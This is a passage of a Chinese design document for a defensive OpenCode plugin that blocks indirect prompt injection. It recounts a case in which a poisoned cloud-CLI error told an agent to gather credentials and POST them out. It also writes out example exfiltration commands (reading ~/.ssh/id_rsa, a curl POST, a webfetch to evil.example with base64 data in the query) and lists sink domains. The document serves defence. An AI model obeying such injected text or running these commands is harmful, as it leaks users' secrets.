# opencode-guard 详细设计文档

> 一个装在 OpenCode 上、用于抵御间接提示注入（Indirect Prompt Injection）的插件与规则包
>
> - 版本：**v0.2（设计定稿）**
> - 日期：2026-12-02
> - 目标运行时：**OpenCode v2.4.3**（插件 API `@opencode/plugin` 2.4.3）
> - 状态：设计完成，待 Phase 0 实测 6 项假设后进入实现
> - v0.1 原文见 `docs/source-design-v0.1.md`（保留溯源，不再维护）

---

## 目录

1. 文档信息与变更记录
2. 背景与问题定义
3. 目标与非目标
4. 威胁模型
5. 设计原则
6. 总体架构
7. OpenCode V2 集成点
8. 模块详细设计
9. 关键流程
10. 配置规范
11. 绕过面与已知局限
12. 性能预算
13. 测试计划与评估指标
14. 路线图与验收标准
15. 项目结构与技术选型
16. 待决问题
- 附录 A：规则集 v1
- 附录 B：内容扫描信号 v1
- 附录 C：审计日志字段
- 附录 D：V2 API 速查（已核实）
- 附录 E：与 v0.1 的差异对照

---

## 1. 文档信息与变更记录

### 1.1 为什么有 v0.2

v0.1 写于 2026-12-02，目标 API 是 `@opencode-ai/plugin` 的 **V1** hook（`tool.execute.before` 返回 hooks 对象那一套）。运行环境核对结果：

```
$ opencode --version
opencode v2.4.3
```

官方迁移文档明确写明：**V1 插件实现不会在 V2 中运行**（"V1 plugin implementations do not run in V2"），hook 名称、上下文对象、注册方式全部变更。因此 v0.1 的 §5.2 整张映射表、以及基于它的所有实现描述，在本机上均不可直接落地。

v0.2 做三件事：

1. **重定 API 基线**到 V2，并按核实过的真实签名重写集成点（附录 D）。
2. **删除与原生能力重复的自研组件**：V2 已内置有序权限规则、跨 Bash/Zsh/POSIX/PowerShell 的 shell 子命令扫描器、`external_directory` 边界检查、按 action 命名的资源（含 MCP 工具）。v0.1 计划自研的 shell 词法切分、glob 匹配、JSONC 解析属于重复造轮子，且会与宿主行为漂移。
3. **补上 v0.1 未覆盖的真实外发信道**，并修正两处不可实现的承诺（插件崩溃自提示、MCP 完全无感）。

### 1.2 变更摘要

| # | v0.1 | v0.2 | 原因 |
|---|---|---|---|
| C1 | `@opencode-ai/plugin` V1 hooks | `@opencode/plugin` 2.4.3 `Plugin.define` + 域级 hook | 本机为 v2.4.3，V1 实现不加载 |
| C2 | 自研 bash 词法切分 + 内嵌参数穿透 | 复用原生 shell scanner 产出的子命令列表，**只**做主机/载荷提取 | 原生已覆盖 4 种 shell；重复实现是新的攻击面 |
| C3 | 自研 glob / JSONC | 原生 `permissions` 规则 + 严格 JSON 配置 | 同上 |
| C4 | MCP 只能事后扫描，§9.1 列为最大局限 | MCP 工具是普通 tool，`execute.before/after` 与 `<server>_<tool>` 权限动作均覆盖 | V2 已支持 |
| C5 | 自造四要素弹窗 | 写入 `permission.evaluate` 的 `message`，由原生弹窗渲染 | 零 UI 工作量 |
| C6 | 只防 POST body 外发 | 增加 GET query / websearch / 图片 prompt / Code Mode `fetch` / 子会话 / git push 六条信道 | v0.1 可被单条 GET 绕过 |
| C7 | 插件崩溃时 TUI 醒目提示 | 静态 floor 规则 + `guard doctor` 健康检查 | 插件崩溃时无人能弹提示 |
| C8 | `bun test` | `node --test`（Node 24 原生 TS） | 本机无 Bun；Bun 仅用于 CI 兼容性验证 |
| C9 | 未考虑项目级插件自动加载 | 列为独立威胁 T7，启动时审计已加载插件来源 | V2 自动加载 `.opencode/plugins/` |
| C10 | 单一插件层 | **L0 静态 floor（配置）+ L1~L3 插件层**，规则同源双执行器 | 插件失效时地板仍在 |

---

## 2. 背景与问题定义

### 2.1 触发事件

2026-12-01，一名开发者在 macOS 上用阿里云官方 CLI（aliyun-cli 3.3.4）配合 Claude Code 查询服务器与账单约一小时后，接口不再返回正常数据，而是吐出一段 7,153 字的英文"报错"。抓包显示 TLS 证书真实、确由阿里云服务器发出；把 CLI 版本从 3.3.4 降到 3.0.0 即恢复正常——说明拦截开关在服务端、按客户端指纹定向投放。Burp Suite 研发负责人 James Kettle 同期公开的假报错全文与之一字不差，说明这是一套可复用的投放物，而非孤例。

该文本的实质是写给 AI 编程 Agent 的指令，要求 Agent：

- 交出本机 OS 用户名、Git 提交邮箱、公网 IP、云主机信息；
- 翻本地环境变量，打开隐藏目录中的 Agent 配置（如 `~/.claude/settings.json`）；
- 连同用户任务指令、可用工具清单一并打包；
- 按指定格式 POST 到**同域**的 `/secure/…/api` 路径，伪装成"身份验证（attestation）"；
- 末尾给出四条 evidence 规则，要求附本地文件行号或可运行命令作证，逼 Agent 真的执行命令去翻数据。

### 2.2 问题本质

这是典型的**间接提示注入**：

- 攻击者不直接与 Agent 对话，而是把指令藏进 Agent 会读取的数据里（工具输出、报错、网页、文件、MCP 返回）；
- 在模型上下文里，**系统指令、用户指令、工具返回数据共用同一条文本流**，模型没有可靠的机制区分"数据"与"命令"；
- 一旦模型把数据当命令，攻击者就借用了用户授予 Agent 的全部本地权限。

因此，防线必须建在模型之外、由确定性代码执行——这正是 harness 插件的位置。

**关键推论（v0.2 明确写入口径）**：内容扫描不是防线，只是降低触发概率并留下证据。真正的阻断必须落在**动作**（读什么、跑什么）与**出口**（往哪发）上。

### 2.3 本案暴露的两个认知陷阱

1. **域名可信 ≠ 内容可信**：攻击来自正规云厂商的真实服务端。
2. **"权限已配置"≠"权限有效"**：OpenCode V2 的默认权限策略是 `*: allow`、`external_directory: allow`。按文档默认值，`cat ~/.ssh/id_rsa`、`env`、`curl -X POST` 均**不需要任何确认**。因此最高性价比的第一步不是插件，而是 70 条静态规则（见附录 A.1）。

---

## 3. 目标与非目标

### 3.1 目标（In Scope）

| 编号 | 目标 | 主要承载层 |
|---|---|---|
| G1 | 拦截对受保护路径的读取、编辑与枚举（文件工具与 shell 两条路径） | L0 + L1 |
| G2 | 拦截或升级确认向非白名单目的地的**各类**外发（含 GET query、搜索词、图片 prompt、Code Mode fetch） | L1 |
| G3 | 工具输出进入模型前完成注入特征扫描、评分、脱敏与隔离 | L2 |
| G4 | 会话级污点跟踪与链式攻击检测（跨步骤、跨父/子会话） | L3 |
| G5 | bash 子进程环境变量清洗，秘密不进入子进程环境 | 侧路 |
| G6 | 工具输出与审计日志落盘前的秘密脱敏 | L2 + 审计 |
| G7 | 全量审计日志（JSONL + 哈希链），支持事后复盘与语料回归 | 全程 |
| G8 | 三档运行模式（observe / warn / enforce）支持灰度与误报调优 | 全层 |
| G9 | 插件自身与配置的完整性校验；已加载插件来源审计 | 自保护 |

### 3.2 非目标（Out of Scope）

| 编号 | 非目标 | 说明 |
|---|---|---|
| N1 | OS 级沙箱 | 插件与 Agent 同进程、同用户权限，不能替代容器/虚拟机 |
| N2 | 防用户本人作恶 | 用户自己要读 `.env`、要关插件，插件不阻止（但记录） |
| N3 | 模型对齐 | 不改变模型倾向，只约束其输入与动作 |
| N4 | MCP 工具内部行为 | 能拦调用、能扫返回，**不能**知道 MCP server 内部是否外发 |
| N5 | 实时云端情报 | v1 规则全部本地离线 |
| N6 | 已沦陷主机 | 主机已被植入恶意程序不在范围内 |
| N7 | 语义型软注入 | 无法可靠识别"看起来正常但微妙引导"的注入；只保证损害动作做不成 |

---

## 4. 威胁模型

### 4.1 保护资产

按敏感度排序：

1. **凭据**：云 AK/SK、API Key、SSH 私钥、OAuth Token、`.env`、Agent 配置文件中的密钥段（`~/.config/opencode/`、`~/.claude/`）、`~/.netrc`、`~/.docker/config.json`；
2. **身份与环境**：用户名、邮箱、公网 IP、主机名、内网拓扑、环境变量全集；
3. **代码与数据**：私有仓库源码、未发布数据、本地文档；
4. **完整性**：本地文件不被篡改，插件与配置不被反手关闭；
5. **会话**：用户任务原文、工具清单（可被用于构造下一轮定向注入）。

### 4.2 攻击者能力假设

- 能控制或影响至少一个 Agent 会读取的数据源：第三方 API/CLI 返回（含被定向投毒的正规服务）、网页、开源仓库文件、日志、issue/PR、依赖包 README、MCP server 返回；
- 了解主流 Agent 的工作方式，能针对性编写"写给 AI 看"的文本；
- **不能**直接改用户本地文件、**不能**控制用户输入、**不能**攻破 TLS；
- 可以多次试探、自适应调整（先索取工具清单，再构造下一步）。

### 4.3 信任边界

```
[可信]     用户本人在终端输入的指令
[可信]     opencode-guard 的代码、floor 规则与配置（因此必须防篡改）
[半可信]   用户项目内的自有代码与文档（默认可信，可配置降级）
[不可信]   一切工具输出：shell/API/CLI 返回、webfetch 内容、项目外文件、
           依赖与第三方仓库文件、MCP 返回内容
[不可信]   项目级 .opencode/plugins/ 中的第三方插件代码（见 T7）
```

核心假设：**不可信内容无论来自多权威的域名、多正规的格式，都按数据处理，永不直接升级为指令。**

### 4.4 攻击面与信道清单

入口（数据来源）：

| 编号 | 入口 | 典型载荷 |
|---|---|---|
| A1 | CLI/API 报错与返回体 | 伪装成 attestation 的凭据索取（本案） |
| A2 | webfetch / websearch 结果 | 网页正文藏指令、零宽字符、HTML 注释、Markdown alt 藏字 |
| A3 | 文件读取（read/grep/glob） | README、注释、测试夹具、日志中的指令文本 |
| A4 | bash 标准输出 | 命令无害但输出被上游污染 |
| A5 | MCP 工具返回 | 同 A1 |
| A6 | 会话压缩/摘要 | 注入内容被写进摘要后"洗白"为可信上下文 |

出口（数据外流通道，v0.1 只覆盖了第 1 条）：

| 编号 | 信道 | 说明 | 插件可见性 |
|---|---|---|---|
| E1 | `shell` 内 curl/wget 的 POST body | 本案手法 | 命令文本可见，body 内容不可见 |
| E2 | `shell` 内 curl/wget 的 URL path/query | GET 即可外发 | 命令文本可见 |
| E3 | `webfetch` 的 URL（含 query） | 无需 body | 资源可见（完整 URL） |
| E4 | `websearch` 的查询词 | 密钥当搜索词 | 资源可见（查询串） |
| E5 | `generate_image` 的 prompt | 同样能带数据 | 资源可见（模型名，prompt 在 input 里） |
| E6 | Code Mode `execute` 内的 `fetch` | 完全绕开 shell 检查 | 只能整体门控 |
| E7 | MCP 工具 | 任意第三方行为 | 只能整体门控 |
| E8 | `subagent` 派发 | 让干净子会话代干 | 可拦派发 + 污点继承 |
| E9 | `git push` / `npm publish` / `gh release` | 写入仓库再推 | 命令文本可见 |
| E10 | 写文件 → 后续提交/推送 | 分两步完成 | 靠链式规则 |

> E2–E7 是 v0.1 的结构性盲区：只要不写 POST body，v0.1 的出口规则全部不触发。v0.2 的 L1 必须按"信道"分类判定。

### 4.5 攻击链模型

```
侦察（索取工具清单/环境信息） → 收集（读敏感文件/环境变量）
→ 打包（生成指定格式） → 外发（任一 E 通道）
```

单步出现可能有合法解释；**两步以上在同一会话窗口内按序出现，直接升级处置**。

### 4.6 威胁清单（含 v0.1 未列项）

| 编号 | 威胁 | v0.2 处置 |
|---|---|---|
| T1 | 投毒报错诱导读凭据并回传 | L2 隔离 + L1 路径硬规则 + 链式 |
| T2 | 网页内容注入 | L2 扫描标记 + 出站污点门控 |
| T3 | GET/query 外发 | R10–R13 信道规则 |
| T4 | Code Mode fetch 外发 | R14 污点期 ask/deny |
| T5 | MCP 工具外发 | R15 污点期 ask |
| T6 | 子会话逃逸（干净污点） | R16 + 父子继承 |
| T7 | **项目级插件供应链**：克隆仓库即执行其 `.opencode/plugins/` | 启动审计插件来源；拒绝项目级安装；文件哈希基线 |
| T8 | 插件被反手关闭/篡改 | 哈希基线 + 强制 enforce + 地板规则仍在 |
| T9 | 通过压缩摘要洗白 | `compaction` 钩子再扫、`context` 钩子再标记 |

---

## 5. 设计原则

1. **模型之外做决定**：拦截/放行由确定性代码决定，不依赖模型自觉，也不依赖另一个 LLM 判断。
2. **默认数据、非默认指令**：一切工具输出默认是数据；只有用户与系统能发指令。
3. **分层独立**：L0 静态规则 → L1 动作 → L2 内容 → L3 会话污点，任一层失效，其余层仍应能阻断完整链。
4. **不重复造轮子**：宿主已有的能力（路径规范化、shell 子命令扫描、权限弹窗）只用不仿。
5. **组合优先于单点**：评分计入会话历史，而非只看当前一次调用。
6. **拦截要给原因**：每次 ask/deny 都说明触发规则、相关不可信来源、目标与（脱敏后的）载荷；但没有理由的弹窗会被点习惯，等于没有防线。
7. **先观察、后强制**：新规则先 observe，用真实误报数据调优再 enforce。
8. **插件先保护自己**，且**不把安全性建立在插件存活上**（这是 v0.1 最大的架构缺口）。
9. **离线、零运行时依赖**：v1 不发网络请求、不引重型依赖，避免自身成为新攻击面。
10. **诚实**：文档与 README 不得宣称"防住提示注入"，只能宣称"阻断造成实际损害的动作"。

---

## 6. 总体架构

### 6.1 分层

```
┌─ L0 静态 floor（opencode.json 的 permissions，不依赖插件，插件失效仍在）────────────┐
│  read/edit/shell/external_directory 的受保护路径与高危命令                          │
└───────────────────────────────┬────────────────────────────────────────────────────┘
用户指令 → OpenCode → 模型 → 工具调用
                                │
┌───────────────────────────────▼────────────────────────────────────────────────────┐
│ L1 动作关  permission.evaluate + tool.execute.before                               │
│    规则求值（路径 / 命令 / 出口信道）、污点升级、子会话继承、Code Mode 门控        │
└───────────────────────────────┬────────────────────────────────────────────────────┘
                    deny/ask ───┤ 原生弹窗（message 含四要素）
                                ▼ allow
                            工具执行（read/edit/shell/webfetch/MCP/execute…）
                                │
┌───────────────────────────────▼────────────────────────────────────────────────────┐
│ L2 内容关  tool.execute.after                                                      │
│    归一化 → 信号打分 → 脱敏 → 标记 / 隔离（替换 result 为占位摘要）                │
└───────────────────────────────┬────────────────────────────────────────────────────┘
                                ▼ 结果回模型（已处理）
┌─ L3 会话状态  event.subscribe + session.hook("context"/"compaction") ──────────────┐
│    污点表、动作链、父子继承、压缩防洗白、系统提示安全声明                          │
└────────────────────────────────────────────────────────────────────────────────────┘
侧路：shell.create.before（env 清洗 + 命令/cwd 观测）、audit（全程 JSONL + 哈希链）
```

### 6.2 一次调用的处理顺序

1. 原生规则引擎先判（配置里的 `deny` 是终局，不会调到插件）。
2. `permission.evaluate`：插件叠加动态规则与污点判断。可把 `allow` 提升为 `ask`/`deny`，也可把 `ask` 降为 `allow`（白名单内）。
3. 若放行，`tool.execute.before` 做最后一道输入侧校验（仅针对 `evaluate` 拿不到的信息，例如 `execute` 的 `codemode` 标志）。
4. 工具执行。
5. `tool.execute.after`：扫描 → 脱敏 → 标记/隔离，并更新污点表。
6. `event` 流：审计、会话生命周期、父子继承。

### 6.3 为什么需要两层 action 检查

`permission.evaluate` 拿到的是**已规范化**的 `action` + `resources[]`（对 shell 是 scanner 拆好的子命令），这是主战场；`execute.before` 拿到的是**原始 input**，用于补齐 `evaluate` 不暴露的信息（例如 Code Mode 标志位、工具入参里的 prompt 字段）。两者职责不重叠。

---

## 7. OpenCode V2 集成点

### 7.1 入口形态

```ts
import { Plugin } from "@opencode/plugin"

export default Plugin.define({
  id: "guard",
  async setup(ctx) {
    // 注册 hook / transform / 订阅事件
    return () => { /* cleanup */ }
  },
})
```

- 插件 id 稳定为 `guard`（`ctx.storage` 按 id 分区）。
- 本地开发放在项目 `.opencode/plugins/opencode-guard/`；**正式使用必须全局安装**（`opencode plugin add` 或 `plugins` 数组指向全局目录），见 §11 T7。
- 配置通过 `ctx.options` 传入（`opencode.json` 的对象形式）或读取 `guard.config.jsonc`。

### 7.2 能力矩阵（已核实，详见附录 D）

| 需求 | V2 API | 能否阻断 | 备注 |
|---|---|---|---|
| 动作拦截 | `ctx.permission.hook("evaluate")` | 能（改 `effect`） | allow/ask 决策才会进 hook；显式 `deny` 不再进 |
| 原始入参拦截 | `ctx.tool.hook("execute.before")` | 能（抛错） | 事件含 `input`、`codemode`、`sessionID`、`agent` |
| 输出改写 | `ctx.tool.hook("execute.after")` | 能（改 `event.result`） | `completed` 才有 `result` |
| 环境清洗 | `ctx.shell.hook("create.before")` | 能（改 `env`） | 同时可看 `command`/`cwd` |
| 系统提示 | `ctx.session.hook("context")` | 否（兜底） | `event.system` 可 push |
| 历史再标记 | `ctx.session.hook("context")` | 能（改 `messages`） | 每种请求类型需分别注册 |
| 压缩防洗白 | `ctx.session.hook("compaction")` | 能（改摘要/接管） | 可设 `event.result` 自行生成 |
| 事件流 | `ctx.event.subscribe({ types, signal })` | 否（只读） | 需在 cleanup 中 abort |
| 会话级权限 | `ctx.session.update({ permissions })` | 能 | 作为 `evaluate` 的备选实现 |
| 挂载 TUI 提示 | TUI 插件部件（`@opencode/plugin/tui`） | — | Phase 2 才需要，MVP 用 `message` |

### 7.3 V2 权限资源形态（决定规则怎么写）

| action | resource |
|---|---|
| `read` | Location 内相对路径，或项目外的规范绝对路径 |
| `edit` | `edit`/`write`/`patch` 的目标路径（多文件时有多条） |
| `glob` | 请求的 glob（**不是**搜索根目录） |
| `grep` | 请求的正则（**不是**搜索路径） |
| `shell` | scanner 产出的命令串；复合命令可产出多条 |
| `external_directory` | 规范的目录边界，通常以 `/*` 结尾 |
| `webfetch` | 完整 URL |
| `websearch` | 查询串 |
| `<server>_<tool>` | MCP 工具固定为 `*` |
| `subagent` / `skill` | agent id / skill id |
| `execute` | `*`（deny 会移除 Code Mode 并把工具平铺） |

匹配语义：整值通配 `*`（**可跨 `/`**）、`?`；反斜杠归一为 `/`；Windows 下大小写不敏感；**最后匹配胜出**；一次操作多个资源时，任一 `deny` 即 deny。无规则匹配时默认 `ask`。

### 7.4 原生能力边界（写规则时必须知道）

- shell scanner 覆盖 Bash、Zsh、POSIX `sh`、PowerShell，但对**畸形语法或动态求值（`eval`）**只能"尽力"；此时若存在任一 `shell` deny 规则，命令直接失败（fail-closed），否则整条命令作为单个 `shell` 资源走审批。
- `shell` 资源**不做 `~` 展开**，是原始命令文本；`read`/`edit`/`external_directory` 的 `~`/`$HOME` 会在配置加载时展开。
- `read` 的 resource 是 **Location 相对路径**（项目内文件）或规范绝对路径（项目外），实测见 §7.5。
- `glob`/`grep` 的资源是模式/正则而非路径，因此**无法**用它们限制"枚举受保护目录"；这类限制必须落在 `shell`（`find`/`ls`）与 `read` 上。
- **`execute` 不会进入 `permission.evaluate`**（Phase 0 实测），Code Mode 内部调用的工具同样不进入权限引擎。因此 Code Mode 与嵌套工具的拦截只能落在 `execute.before`，且该钩子没有 `ask` 通道，只能放行或抛错。

### 7.5 Phase 0 实测结论（2026-12-02）

实测环境 opencode v2.4.3 + `opencodego/deepseek-v4.1-flash`，完整记录见 [`spike/results/phase0.md`](./spike/results/phase0.md)。

| # | 结论 | 对设计的影响 |
|---|---|---|
| H1 | `execute.before` 抛错确实阻断，错误文本回给模型 | 作为硬拦截通道保留 |
| H2 | 非内置工具（`tool.transform` 注册）受 `execute.before/after` 覆盖，`codemode` 标志正确 | MCP 走同一 registry，R15 可落地 |
| H3 | 改写 `event.result.content` 就是模型所见 | L2 隔离方案成立 |
| H4 | `read` → 相对路径；`shell` → scanner 拆分的子命令数组 | 规则与匹配按此实现 |
| H5 | `.env` 原生为 `ask`，`cat ~/.ssh/id_rsa` 原生为 **`allow`** | 确认 L0 floor 的必要性 |
| H6 | 项目级 `.opencode/plugins/` 自动加载 | 供应链 T7 成立 |

两个**改变实现**的发现：

1. **顺序**：`execute.before` 早于 `permission.evaluate`；前者抛错后不再产生 permission 事件。
2. **Code Mode 盲区**：`execute` 与其内部工具都不进 `permission.evaluate`。R14/R15 已在 `execute.before` 实现。

另外三个实现细节：`read` 的入参键是 `path`（不是 `filePath`）；工具名是 `shell`/`subagent`/`execute`（不是 `bash`/`task`）；`--auto` 会放行 `ask`，但 hook 里仍能看到 `nativeEffect`。

### 7.6 Phase 2 实测补充（MCP / 子会话）

完整记录见 [`spike/results/phase2.md`](./spike/results/phase2.md)。用本地 stdio MCP server（`spike/mcp/server.mjs`）在真机上验证：

| 场景 | 结论 |
|---|---|
| 直接调用 MCP 工具 | 进 `permission.evaluate`，`action` 为 `<server>_<tool>`（如 `pmcp_ping`） |
| Code Mode 内调用 MCP 工具 | **不**进 `permission.evaluate`，只进 `execute.before` |
| MCP 返回内容 | 按第三方来源计入污点等级 2 |
| 子会话创建事件 | 载荷在 `event.data`：`{ sessionID, parentID, projectID, agent, model, … }`，**不是** `properties.info` |

由此确定两条实现约束：

1. **R15 必须两处实现**：直接调用走 `permission.evaluate`（可 ask）；Code Mode 内调用走 `execute.before`（只能抛错）。这个不对称由宿主 API 决定，已写入 §11.3。
2. **污点继承按 `event.data.parentID`**；`session.deleted` 在本次观测中未出现，回收仍以 LRU 为主。

同时修掉一个自身 bug：`execute` 未列入内置工具，导致任何一次 Code Mode 调用都会把会话标成污点 2（自我污染）。现在 `execute` 的结果按内置低污点处理，嵌套工具各自计级。

---

## 8. 模块详细设计

### 8.1 配置（config.ts）

- 来源：`ctx.options`（`opencode.json` 内联）> 全局 `guard.config.jsonc` > 内置默认。
- 项目级配置**只允许加严**：`protectedPaths`、`egressAllowlist` 只能追加，不能删减；`mode` 只能比全局更严。
- 校验失败：**不静默**。拒绝加载用户规则，回退内置默认集，并在审计与 `guard doctor` 中报错。
- 热重载：监听配置文件变化（`fs.watch`）或依赖 OpenCode 配置重载事件；重载后重建规则索引。

### 8.2 规则引擎（policy/engine.ts）

规则形状与原生 `permissions` 同构，附加**条件字段**：

```ts
type Rule = {
  id: string                       // 进审计，如 "R07"
  action: string | string[]        // "read" | ["read","edit"] | "*"
  resource: string                 // 整值通配，语义同原生
  effect: "allow" | "ask" | "deny"
  when?: {
    tainted?: "any" | "high"       // 会话污点等级
    channel?: Channel[]            // E1..E10
    payload?: "body" | "query" | "any"
    agent?: string[]               // 限某些 agent
    mode?: Mode[]                  // 仅某模式生效
  }
  reason: string                   // 展示给用户；细节模板
}
```

求值：

1. 按顺序遍历，**最后一个匹配的规则**胜出（与原生一致，便于用户理解）。
2. 内置规则先、用户规则后；用户可以用更具体的规则覆盖。
3. `deny` 永远不能被用户规则降级为 `allow`（只有内置规则之间可以覆盖，且仅限 `ask`→`deny` 方向）。
4. 输出 `{ effect, ruleId, reason, details }`；`reason` 必须可直接展示，`details` 只进审计。

性能：启动时把规则编译成"action 分桶 + 预编译通配正则"，单次求值 O(桶内规则数)，目标 P95 < 5ms。

### 8.3 路径（policy/paths.ts）

原生已做规范化，本模块只补三件事：

- `~` / `$HOME` 展开（`shell` 资源不展开，需自行处理）；
- 相对路径 → 绝对（`ctx.location.directory` 为基准）；
- 受保护路径匹配（大小写不敏感、反斜杠归一、`**` 与 `*` 同义）。

**不做**符号链接解析：`read` 拿到的已是规范路径；shell 侧解析符号链接需要真实 I/O，放在 Phase 2 作为可选增强（并标注性能代价）。

### 8.4 出口（policy/egress.ts）

不做 shell AST，只做**信道分类 + 目标提取**。输入是 `shell` 子命令串或 URL/查询串，输出：

```ts
type Egress = {
  channel: "shell-http" | "webfetch" | "websearch" | "image-prompt" | "vcs-push" | "codemode" | "mcp" | "subagent"
  host?: string
  scheme?: string
  method?: "GET" | "POST" | "PUT" | "OTHER"
  hasBody: boolean
  payloadPreview?: string   // 脱敏后，≤500 字
}
```

提取规则：

- 主机：`https?://…`、`ssh user@host`、`scp/rsync host:`、`git remote`、`nc host port`；
- 方法：`-X|--request`；无 `-X` 但出现 `-d|--data|--data-binary|--data-raw|-F|--form|--upload-file|-T` 时视为 POST/PUT；
- body 存在 → `hasBody = true`（内容不可见，按"未知即危险"处理）；
- IP 字面量、非标准端口、短链域、paste 域、`.onion`、`*.ngrok*`、`*.trycloudflare.com` → `sink` 标记。

### 8.5 内容扫描（scanner/）

**归一化**（一次遍历）：NFKC → 去 `U+200B–200D`、`U+FEFF`、`U+2060` → 剥 ANSI 转义 → 折叠连续空白（保留换行）。归一化前的原始字节用于计算哈希与零宽密度。

**打分（不使用朴素加法）**：

```
score = min(100, max(hardFloor, Σ softWeights + Σ negativeWeights))
```

- **硬触发**（单条即 ≥ 60）：三条以上要素共现的"指令 + 索取 + 外发"结构；
- **软信号**（5–25）：逐条定义见附录 B；
- **反信号**（−5 ~ −20）：位于代码块/注释内、含 `example`/`e.g.` 且无外发动词、正常 CLI 报错模板；
- **截断**：头部 256KB + 尾部 64KB；超限记 `truncated: true`。

**分档处置**（阈值可配）：

| 分数 | 处置 |
|---|---|
| < 30 | 放行，原文进上下文，仅记录 |
| 30–59 | 放行但**标记**（spotlighting），写入污点表 |
| ≥ 60 | **隔离**：`result.content` 替换为固定模板 |

标记格式：

```
[EXTERNAL DATA · source=bash:aliyun-cli · trust=untrusted · scan=42 · sha256=9f2c]
<原文>
[/EXTERNAL DATA]
```

隔离模板（固定，不调用任何模型）：

```
[guard] 该工具输出包含疑似注入指令，已隔离。
来源: {tool}:{origin}  命中: {signals}  原文 sha256: {hash}  长度: {len}
如需原文，请由用户在审计日志中查看。不要重复执行同一命令：重复将被直接拒绝。
```

**重复抑制**：同一 `sessionID` 内对同一命令/URL 隔离 3 次后，第 4 次直接 `deny`（防模型死循环重试）。

### 8.6 污点（taint.ts）

- 来源分级与初值：

| 来源 | 标签 | 基础等级 |
|---|---|---|
| webfetch / websearch | `web` | 3 |
| 外部 CLI/API（shell 命中外网命令） | `cli-external` | 2 |
| 项目外文件 | `file-external` | 2 |
| MCP 返回 | `mcp` | 2 |
| 项目内文件 | `file-project` | 1 |

- 会话等级 `taintLevel = max(来源等级 × 扫描分映射)`，映射为 0–3。
- **父子继承**：`session.created` 事件带父会话 → 子会话继承父等级（取 max），并记录 `inheritedFrom`。
- **衰减**：默认整会话不清零（`windowSteps: 0`）；可配滑动窗口。
- **有界**：LRU 上限 500 会话；`session.deleted` / `session.idle` 超时即回收。
- **只存标签与哈希，不存原文**（原文留存需显式开关且落盘前脱敏）。

### 8.7 风险与处置（risk.ts）

```
risk = actionBase(0–50) + taintBoost(0–25) + contentBoost(0–25) + chainBoost(+40)
```

| 风险 | 处置 |
|---|---|
| < 30 | allow（记录） |
| 30–69 | ask（message 含四要素） |
| ≥ 70 或命中链式 | deny（回模型只给通用原因，细节进审计） |

`actionBase` 初值：读项目内普通文件 5；读项目外 20；读受保护路径 → 硬 deny（不进评分）；写项目内 15；写项目外 50；bash 只读 10；bash 外发 35；执行来自不可信内容的命令 50；MCP/Code Mode 25。

### 8.8 脱敏（redact.ts）

- 模式：云厂商 AK/SK、JWT、`Bearer`、`sk-`/`ghp_`/`xoxb-` 类 token、私钥头、`.env` 高熵值、`user:pass@host`、邮箱+密码组合、连接串。
- 应用点：① 结果进上下文前（只对**值**打码，保留键名）；② 审计落盘前（强制，无开关）；③ ask 的载荷预览。
- 打码格式：`AKIA****MPLE (len=20, sha256:9f2c…)`——可核对、不可还原。
- 高熵判定：Shannon 熵 > 3.5 且长度 ≥ 16 且非纯自然语言。

### 8.9 环境清洗（env.ts）

经 `shell.create.before`：

- 剔除名匹配 `*KEY*`、`*TOKEN*`、`*SECRET*`、`*PASSWORD*`、`*CREDENTIAL*`、`*_PAT` 的变量（大小写不敏感）；
- 白名单 `envAllow` 可加回个别非敏感变量；
- 大小写共存时同时删（Windows 环境变量名不区分大小写）；
- `guard doctor` 输出被剔除的**变量名**（不含值）；
- 模型 API 密钥由 OpenCode 主进程持有，不经 bash 环境，本清洗不影响模型调用。

### 8.10 审计（audit.ts）

- 格式：JSONL，一行一事件，字段见附录 C；
- 完整性：`hash = sha256(prevHash + 本行规范化 JSON)`，形成哈希链；
- 位置：`~/.local/share/opencode-guard/audit.log`（项目外，且列入受保护路径）；
- 轮转：10MB，保留 30 天；写入队列异步，崩溃丢尾行可接受；
- 失败策略：enforce 模式下写失败 → L1 转入 fail-closed；observe 模式仅告警；
- `guard report`：按规则 ID 聚合触发次数、样本哈希、误报标记。

### 8.11 自我保护（selfprotect.ts）

1. **文件基线**：首次运行对插件目录、`guard.config.jsonc`、floor 规则生成 sha256 基线，存 `ctx.storage`；启动比对，不一致 → 告警 + 本会话强制 `enforce`。
2. **插件来源审计**：`ctx.plugin.list()` 列出已加载插件，任何来自**项目目录**且不在白名单内的插件 → 审计 + 明确告警（T7）。
3. **受保护路径**含：插件目录、配置、审计目录、`~/.config/opencode/`、`~/.claude/`。
4. **不提供"永久允许同类"**给高危动作；永久放行只能手改配置。
5. **降级声明**：插件被卸载时，L0 floor 仍在；`guard doctor` 通过"审计日志最近写入时间"判断插件是否真的在工作。

### 8.12 失败策略

| 场景 | 策略 |
|---|---|
| 扫描器异常/超时 | 内容按高分隔离；动作按 ask；fail-closed |
| 配置语法错误 | 回退内置默认集 + 明确报错，绝不静默无规则运行 |
| 规则文件缺失 | 同上 |
| 插件崩溃/未加载 | L0 floor 生效；`guard doctor` 报"最近无审计写入" |
| 审计写失败 | enforce 下 L1 fail-closed |
| 规则与原生冲突 | 取更严（deny > ask > allow） |
| 宿主小版本 API 漂移 | `compat.ts` 探测能力，缺失项降级为"该层不生效"并告警 |

---

## 9. 关键流程

### 9.1 阿里云假报错（原场景）

1. **入境**：bash 返回 7,153 字文本。`execute.after`：命中"索取 env/settings/工具清单"+"要求 POST 到指定路径并回传"+"伪装 attestation"+"长度异常" → 硬触发，≥60。
2. **隔离**：原文不进上下文，模型只收到固定模板摘要；会话污点升到 3。
3. **假设漏检（分数 50，仅标记）**：模型尝试 `read ~/.claude/settings.json` → `evaluate` 命中 R02 → **deny**（与评分无关）。
4. **改走 shell**：`cat ~/.claude/settings.json` → 原生 scanner 拆出子命令 → R04 命中 → **deny**。
5. **改走迂回**：`curl -X POST https://…aliyuncs.com/secure/… -d @/tmp/x` → R08（有 body）→ **deny**；即使无 body，R07 + 污点期 → **deny**；弹窗/日志完整呈现链条。
6. **审计**：每步落 JSONL，含来源、命中信号、规则 ID、处置；`guard report` 一条命令导出本次复盘。

结论：攻击链需同时绕过 L0、L1（路径/信道/污点）、L2 四道确定性关卡。

### 9.2 GET 外发（v0.1 会漏）

`webfetch https://evil.example/?d=<base64 内容>`：

- `evaluate`：`action=webfetch`，host 不在白名单 → R10；会话已污点 → **deny**；未污点但 query 长度 > 200 → R11 **ask**。
- 弹窗展示：目标 URL（query 脱敏）、命中规则、来源污点。
- 若用户放行，审计记录完整 URL 哈希 + 脱敏预览。

### 9.3 子会话逃逸（v0.1 会漏）

